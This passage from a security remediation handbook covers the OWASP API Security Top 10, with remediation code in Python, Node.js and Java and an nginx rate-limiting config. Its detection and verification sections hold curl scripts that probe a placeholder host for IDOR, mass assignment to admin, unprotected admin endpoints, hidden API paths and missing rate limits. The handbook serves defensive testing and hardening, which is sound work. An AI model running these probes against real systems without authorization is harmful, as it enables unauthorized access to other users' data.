| OWASP ASVS v4.0 | V7.1.2 | Log content validation |
| NIST SP 800-53 rev5 | AU-9 | Protection of audit information |
| NIST SP 800-53 rev5 | SI-10 | Information input validation |
| PCI DSS v4.0 | Requirement 10.3 | Audit trails protected against modification |
| ISO/IEC 27001:2022 | A.8.15 | Logging |
| CIS Controls v8 | Control 8 / Safeguard 8.9 | Audit log management |
| ACSC Essential Eight | Application Hardening | Input sanitisation for logging |

---

## 87. API Security (OWASP API Top 10)

### What it is

The OWASP API Security Top 10 identifies the most critical API-specific vulnerabilities, distinct from the traditional web application Top 10. APIs expose business logic directly and often lack the presentation-layer controls of web UIs. The primary risks are: Broken Object-Level Authorization (BOLA/IDOR), Broken Authentication, Broken Object Property-Level Authorization (mass assignment + excessive data exposure), Unrestricted Resource Consumption, Broken Function-Level Authorization, Unrestricted Access to Sensitive Business Flows, Server-Side Request Forgery, Security Misconfiguration, Improper Inventory Management, and Unsafe Consumption of APIs.

### Impact

BOLA/IDOR: access any user's data by changing an ID parameter. Mass assignment: set admin=true by including it in a request body. Broken function-level auth: call admin endpoints as a regular user. Improper inventory management: shadow APIs and deprecated endpoints remain accessible without monitoring. Security misconfiguration: verbose error messages, missing CORS headers, default credentials on API gateways.

### Detection

```bash
# 1. BOLA/IDOR — access another user's resource
TOKEN=$(curl -s -X POST https://target.com/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"user@test.com","password":"pass123"}' | jq -r '.token')

# Try accessing other users' data by incrementing/changing IDs
for id in 1 2 3 100 101; do
    status=$(curl -s -o /dev/null -w "%{http_code}" \
      "https://target.com/api/users/${id}/profile" \
      -H "Authorization: Bearer ${TOKEN}")
    echo "User ${id}: ${status}"
done
# If IDs other than your own return 200 — BOLA confirmed

# 2. Mass assignment — add unexpected fields
curl -s -X PUT https://target.com/api/users/me \
  -H "Authorization: Bearer ${TOKEN}" \
  -H "Content-Type: application/json" \
  -d '{"name": "Test", "role": "admin", "is_admin": true, "credit_balance": 99999}'
# Check if role/admin/balance fields were accepted

# 3. Broken function-level authorization
# As regular user, try admin endpoints
curl -s -X GET "https://target.com/api/admin/users" \
  -H "Authorization: Bearer ${TOKEN}"
curl -s -X DELETE "https://target.com/api/admin/users/5" \
  -H "Authorization: Bearer ${TOKEN}"
# If 200 instead of 403 — broken function-level auth

# 4. Excessive data exposure
curl -s "https://target.com/api/users/me" \
  -H "Authorization: Bearer ${TOKEN}" | jq 'keys'
# Check for fields that shouldn't be in the response:
# password_hash, ssn, internal_notes, api_keys, etc.

# 5. API inventory — discover undocumented endpoints
# Check common paths
for path in /api/v1 /api/v2 /api/internal /api/debug /api/admin \
            /api/graphql /api/swagger /api/docs /api/health; do
    status=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com${path}")
    echo "${path}: ${status}"
done

# 6. Rate limiting check
for i in $(seq 1 100); do
    curl -s -o /dev/null -w "%{http_code}\n" \
      "https://target.com/api/users/me" \
      -H "Authorization: Bearer ${TOKEN}"
done | sort | uniq -c
# If all 100 return 200 — no rate limiting

# 7. Security misconfiguration
curl -s -I "https://target.com/api/users" | grep -iE "server:|x-powered-by:|x-debug"
# Verbose headers leak technology stack

# Trigger error with malformed input
curl -s -X POST "https://target.com/api/users" \
  -H "Content-Type: application/json" \
  -d '{"invalid' | jq '.stack_trace // .error'
# Stack traces in error responses = information disclosure
```

### Remediation

**BOLA/IDOR — Object-level authorization (Python / FastAPI):**

```python
from fastapi import FastAPI, Depends, HTTPException
from sqlalchemy.orm import Session

app = FastAPI()

# CRITICAL: Every endpoint that accesses a resource by ID must verify ownership

def get_current_user(token: str = Depends(oauth2_scheme)):
    """Extract and verify the authenticated user."""
    return decode_token(token)

@app.get("/api/users/{user_id}/profile")
async def get_user_profile(
    user_id: int,
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    # Object-level authorization check
    if user_id != current_user.id and not current_user.is_admin:
        raise HTTPException(status_code=403, detail="Not authorized")

    profile = db.query(UserProfile).filter(UserProfile.user_id == user_id).first()
    if not profile:
        raise HTTPException(status_code=404, detail="Not found")

    return profile

# Pattern: authorization helper for reuse across endpoints
def authorize_resource_access(
    resource_owner_id: int,
    current_user: User,
    allow_admin: bool = True
):
    """Reusable authorization check — call in every resource endpoint."""
    if resource_owner_id == current_user.id:
        return  # Owner access
    if allow_admin and current_user.is_admin:
        return  # Admin access
    raise HTTPException(status_code=403, detail="Not authorized to access this resource")

@app.get("/api/users/{user_id}/orders")
async def get_user_orders(user_id: int, current_user: User = Depends(get_current_user)):
    authorize_resource_access(user_id, current_user)
    return get_orders_for_user(user_id)

@app.get("/api/orders/{order_id}")
async def get_order(order_id: int, current_user: User = Depends(get_current_user)):
    order = get_order_by_id(order_id)
    if not order:
        raise HTTPException(status_code=404)
    # Check ownership on the fetched resource, not just URL params
    authorize_resource_access(order.user_id, current_user)
    return order
```

**Mass assignment protection (Node.js / Express):**

```javascript
// 1. Allowlist pattern — only permit specific fields
const ALLOWED_UPDATE_FIELDS = new Set(['name', 'email', 'avatar_url', 'bio']);
const ADMIN_ONLY_FIELDS = new Set(['role', 'is_admin', 'credit_balance', 'permissions']);

function filterFields(body, allowedFields) {
    const filtered = {};
    for (const [key, value] of Object.entries(body)) {
        if (allowedFields.has(key)) {
            filtered[key] = value;
        }
    }
    return filtered;
}

app.put('/api/users/me', authenticate, async (req, res) => {
    // Only allow whitelisted fields — everything else is silently dropped
    const updates = filterFields(req.body, ALLOWED_UPDATE_FIELDS);

    // Verify no admin-only fields leaked through
    for (const field of ADMIN_ONLY_FIELDS) {
        if (req.body[field] !== undefined) {
            // Log the attempt for security monitoring
            logger.warn('Mass assignment attempt', {
                user: req.user.id,
                field,
                ip: req.ip,
            });
        }
    }

    await User.update(updates, { where: { id: req.user.id } });
    res.json({ success: true });
});

// 2. Mongoose — use select() to control output fields
// Prevent excessive data exposure
const userSchema = new mongoose.Schema({
    name: String,
    email: String,
    passwordHash: { type: String, select: false },  // never returned by default
    ssn: { type: String, select: false },
    internalNotes: { type: String, select: false },
    role: { type: String, default: 'user' },
});

app.get('/api/users/:id', authenticate, async (req, res) => {
    const user = await User.findById(req.params.id);
    // select: false fields are automatically excluded

    // Object-level auth
    if (user._id.toString() !== req.user.id && !req.user.isAdmin) {
        return res.status(403).json({ error: 'Not authorized' });
    }
    res.json(user);
});
```

**Broken function-level authorization (Java / Spring Boot):**

```java
// 1. Method-level security annotations
import org.springframework.security.access.prepost.PreAuthorize;

@RestController
@RequestMapping("/api")
public class UserController {

    // Regular user endpoint — any authenticated user
    @GetMapping("/users/me")
    @PreAuthorize("isAuthenticated()")
    public ResponseEntity<UserDTO> getMyProfile(Authentication auth) {
        return ResponseEntity.ok(userService.getProfile(auth.getName()));
    }

    // Admin-only endpoint
    @GetMapping("/admin/users")
    @PreAuthorize("hasRole('ADMIN')")
    public ResponseEntity<List<UserDTO>> getAllUsers() {
        return ResponseEntity.ok(userService.getAllUsers());
    }

    @DeleteMapping("/admin/users/{id}")
    @PreAuthorize("hasRole('ADMIN')")
    public ResponseEntity<Void> deleteUser(@PathVariable Long id) {
        userService.deleteUser(id);
        return ResponseEntity.noContent().build();
    }

    // Object-level + function-level combined
    @GetMapping("/users/{id}/orders")
    @PreAuthorize("isAuthenticated()")
    public ResponseEntity<List<OrderDTO>> getUserOrders(
            @PathVariable Long id, Authentication auth) {
        // Function-level: authenticated
        // Object-level: must be owner or admin
        User requester = userService.getByUsername(auth.getName());
        if (!requester.getId().equals(id) && !requester.isAdmin()) {
            return ResponseEntity.status(403).build();
        }
        return ResponseEntity.ok(orderService.getOrdersByUser(id));
    }
}

// 2. Security configuration — deny by default
@Configuration
@EnableMethodSecurity
public class SecurityConfig {
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/api/auth/**").permitAll()
                .requestMatchers("/api/admin/**").hasRole("ADMIN")
                .requestMatchers("/api/internal/**").denyAll()  // block internal APIs
                .anyRequest().authenticated()  // deny by default
            );
        return http.build();
    }
}
```

**API inventory management and security misconfiguration:**

```python
# 1. Response sanitization — strip sensitive headers and error details
from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse
from starlette.middleware.base import BaseHTTPMiddleware

app = FastAPI(
    # Disable auto-generated docs in production
    docs_url=None if os.getenv("ENV") == "production" else "/docs",
    redoc_url=None if os.getenv("ENV") == "production" else "/redoc",
    openapi_url=None if os.getenv("ENV") == "production" else "/openapi.json",
)

class SecurityHeadersMiddleware(BaseHTTPMiddleware):
    async def dispatch(self, request: Request, call_next):
        response = await call_next(request)
        # Remove technology fingerprinting headers
        response.headers.pop("server", None)
        response.headers.pop("x-powered-by", None)
        # Add security headers
        response.headers["X-Content-Type-Options"] = "nosniff"
        response.headers["X-Frame-Options"] = "DENY"
        response.headers["Cache-Control"] = "no-store"
        return response

app.add_middleware(SecurityHeadersMiddleware)

# 2. Global exception handler — never leak stack traces
@app.exception_handler(Exception)
async def global_exception_handler(request: Request, exc: Exception):
    # Log full error internally
    logger.error(f"Unhandled exception: {exc}", exc_info=True)
    # Return generic error to client
    return JSONResponse(
        status_code=500,
        content={"error": "Internal server error"}
        # NEVER include: str(exc), traceback, SQL query, etc.
    )

# 3. API versioning and deprecation tracking
API_VERSIONS = {
    "v1": {"status": "deprecated", "sunset": "2025-06-01"},
    "v2": {"status": "current"},
}

@app.middleware("http")
async def version_check(request: Request, call_next):
    path = request.url.path
    for version, meta in API_VERSIONS.items():
        if f"/api/{version}/" in path:
            if meta["status"] == "deprecated":
                response = await call_next(request)
                response.headers["Deprecation"] = "true"
                response.headers["Sunset"] = meta.get("sunset", "TBD")
                response.headers["Link"] = '</api/v2/>; rel="successor-version"'
                return response
    return await call_next(request)
```

```yaml
# 4. Rate limiting configuration (nginx or API gateway)
# Per-endpoint rate limits — different limits for different operations
limit_req_zone $binary_remote_addr zone=auth:10m rate=5r/m;    # login: 5/min
limit_req_zone $binary_remote_addr zone=api:10m rate=100r/m;   # general: 100/min
limit_req_zone $binary_remote_addr zone=search:10m rate=30r/m; # search: 30/min

server {
    location /api/auth/ {
        limit_req zone=auth burst=3 nodelay;
        proxy_pass http://backend;
    }

    location /api/search {
        limit_req zone=search burst=10 nodelay;
        proxy_pass http://backend;
    }

    location /api/ {
        limit_req zone=api burst=20 nodelay;
        proxy_pass http://backend;
    }

    # Block internal/debug endpoints from external access
    location /api/internal/ {
        deny all;
        return 404;
    }

    location /api/debug/ {
        deny all;
        return 404;
    }
}
```

### Verification

```bash
# 1. BOLA: access another user's resource
#    Expected: 403 Forbidden (not 200 with data)

# 2. Mass assignment: send role=admin in update request
#    Expected: role field ignored, user remains non-admin
curl -s -X PUT https://target.com/api/users/me \
  -H "Authorization: Bearer ${TOKEN}" \
  -H "Content-Type: application/json" \
  -d '{"name":"test","role":"admin"}' && \
curl -s https://target.com/api/users/me \
  -H "Authorization: Bearer ${TOKEN}" | jq '.role'
# Expected: "user" (not "admin")

# 3. Function-level auth: admin endpoint as regular user
#    Expected: 403 Forbidden

# 4. Excessive data: check response for sensitive fields
curl -s https://target.com/api/users/me \
  -H "Authorization: Bearer ${TOKEN}" | \
  python3 -c "
import sys, json
data = json.load(sys.stdin)
sensitive = ['password', 'password_hash', 'ssn', 'api_key', 'secret']
found = [k for k in data if any(s in k.lower() for s in sensitive)]
print(f'Sensitive fields exposed: {found}' if found else 'CLEAN')
"

# 5. Error handling: trigger error, verify no stack trace
curl -s -X POST https://target.com/api/users \
  -H "Content-Type: application/json" \
  -d '{"invalid json' | jq 'has("stack_trace", "traceback")'
# Expected: false (no stack traces in response)

# 6. API inventory: verify deprecated/internal endpoints are blocked
curl -s -o /dev/null -w "%{http_code}" https://target.com/api/internal/health
# Expected: 404 or 403

# 7. Rate limiting: exceed threshold
for i in $(seq 1 20); do
    curl -s -o /dev/null -w "%{http_code}\n" \
      -X POST https://target.com/api/auth/login \
      -H "Content-Type: application/json" \
      -d '{"email":"test@test.com","password":"wrong"}'
done | tail -5
# Expected: 429 responses after threshold

# 8. Security headers check
curl -s -I https://target.com/api/users/me \
  -H "Authorization: Bearer ${TOKEN}" | \
  grep -iE "server:|x-powered-by:|x-content-type|x-frame"
# Expected: no Server/X-Powered-By; X-Content-Type-Options and X-Frame-Options present
```

### Related Compliance Frameworks

| Framework | Control | Relevance |
|-----------|---------|-----------|
| OWASP ASVS v4.0 | V4.1 | Access control (BOLA prevention) |
| OWASP ASVS v4.0 | V4.2 | Operation-level access control |
| OWASP ASVS v4.0 | V13 | API and web service security |
| NIST SP 800-53 rev5 | AC-3 | Access enforcement |
| NIST SP 800-53 rev5 | AC-6 | Least privilege |
| NIST SP 800-53 rev5 | CM-7 | Least functionality (API inventory) |
| PCI DSS v4.0 | Requirement 6.2.4 | Secure coding practices |
| PCI DSS v4.0 | Requirement 7.2 | Access control systems |
| ISO/IEC 27001:2022 | A.8.3 | Information access restriction |
| ISO/IEC 27001:2022 | A.8.28 | Secure coding |
| CIS Controls v8 | Control 3 / Safeguard 3.12 | Segment data processing and storage |
| CIS Controls v8 | Control 16 / Safeguard 16.11 | Application software security |
| ACSC Essential Eight | Application Hardening | API security controls |

---

*End of Remediation Handbook v1.4*
*Sections: 87 (web app + auth + infrastructure + wireless + physical + SE + advanced + responsible use + malware + network + enterprise + automated remediation + advanced technique classes)*
